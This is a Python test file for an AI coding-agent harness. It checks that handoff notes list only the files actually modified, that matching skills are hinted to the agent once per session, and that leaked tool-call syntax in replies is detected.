def test_force_files_section_overrides_the_drafter():
    from duende.context import force_files_section
    note = (
        "## Task\nfix it\n\n"
        "## Files touched\n- Navbar.tsx\n- About.tsx\n- Stats.tsx\n\n"
        "## Next steps\n- keep going"
    )
    fixed = force_files_section(note, ["Hero.tsx"])
    assert "- Hero.tsx" in fixed
    assert "Navbar.tsx" not in fixed and "About.tsx" not in fixed
    assert "## Next steps" in fixed and "- keep going" in fixed


def test_force_files_section_appends_when_absent():
    from duende.context import force_files_section
    fixed = force_files_section("## Task\nfix it", ["a.py"])
    assert "## Files touched" in fixed and "- a.py" in fixed


def test_force_files_section_says_none_when_nothing_changed():
    from duende.context import force_files_section
    fixed = force_files_section("## Files touched\n- imagined.py", [])
    assert "no files modified" in fixed and "imagined.py" not in fixed


def test_note_prompt_separates_observed_from_hypotheses():
    from duende.context import NOTE_PROMPT
    assert "## Observed" in NOTE_PROMPT and "## Hypotheses" in NOTE_PROMPT
    assert "UNVERIFIED" in NOTE_PROMPT


# --------------------------------------------------------- skill routing
def test_skill_hint_names_the_matching_skill(tmp_path):
    """use_skill was called ZERO times in the 2026-07-21 run — so the
    harness now does the matching and says the name out loud."""
    _write_skill(tmp_path, "verify-frontend-renders",
                 "Verify a page really looks right, stylesheet compiled")
    agent, _ = make_agent(tmp_path, [text_reply("ok")])
    agent.run_turn("the landing page renders unstyled, verify it looks right")
    hints = [m for m in agent.messages
             if m.get("role") == "user" and "skills look relevant" in (m.get("content") or "")]
    assert len(hints) == 1
    assert "verify-frontend-renders" in hints[0]["content"]


def test_skill_hint_silent_when_nothing_matches(tmp_path):
    _write_skill(tmp_path, "babylonjs-poc", "Build a babylonjs canvas demo")
    agent, _ = make_agent(tmp_path, [text_reply("ok")])
    agent.run_turn("write a roman numeral converter with tests")
    assert not any("skills look relevant" in (m.get("content") or "")
                   for m in agent.messages)


def test_skill_hint_fires_once_per_session(tmp_path):
    _write_skill(tmp_path, "tailwind-v4", "Tailwind v4 needs the postcss plugin")
    agent, _ = make_agent(tmp_path, [text_reply("a"), text_reply("b")])
    agent.run_turn("tailwind styles are not applying")
    agent.run_turn("tailwind styles are still not applying")
    hints = [m for m in agent.messages
             if "skills look relevant" in (m.get("content") or "")]
    assert len(hints) == 1  # repeating it every turn is just noise


def test_match_skills_uses_distinctive_name_tokens(tmp_path):
    """'prisma' identifies one skill; 'verify' identifies three, so it must
    not drag them all in."""
    from duende.tools.skills import match_skills
    _write_skill(tmp_path, "prisma-7", "Prisma 7 driver adapter setup")
    _write_skill(tmp_path, "verify-web-app", "Headless page check")
    _write_skill(tmp_path, "verify-server-app", "Build, probe, stop")
    _write_skill(tmp_path, "verify-frontend-renders", "Stylesheet really compiled")
    cfg = Config(workspace=tmp_path)
    assert [e.name for e in match_skills(cfg, "prisma client cannot connect")] == ["prisma-7"]
    assert match_skills(cfg, "verify the tests pass") == []


def test_xml_style_tool_syntax_in_content_is_caught():
    """T19 live: the model bled `</parameter></function>` into the content
    channel. The detector knew Qwen's <tool_call> and the JSON key, not this."""
    from duende.llm import ChatReply
    agent = Agent.__new__(Agent)
    agent._tools = {"run_command": None, "read_file": None}

    leak = agent._detect_leak(ChatReply(content="doing it now\n</parameter>\n</function>"))

    assert leak is not None and "NOT executed" in leak


def test_ordinary_prose_is_not_a_leak():
    from duende.llm import ChatReply
    agent = Agent.__new__(Agent)
    agent._tools = {"run_command": None, "read_file": None}

    assert agent._detect_leak(ChatReply(content="I ran read_file on the config.")) is None
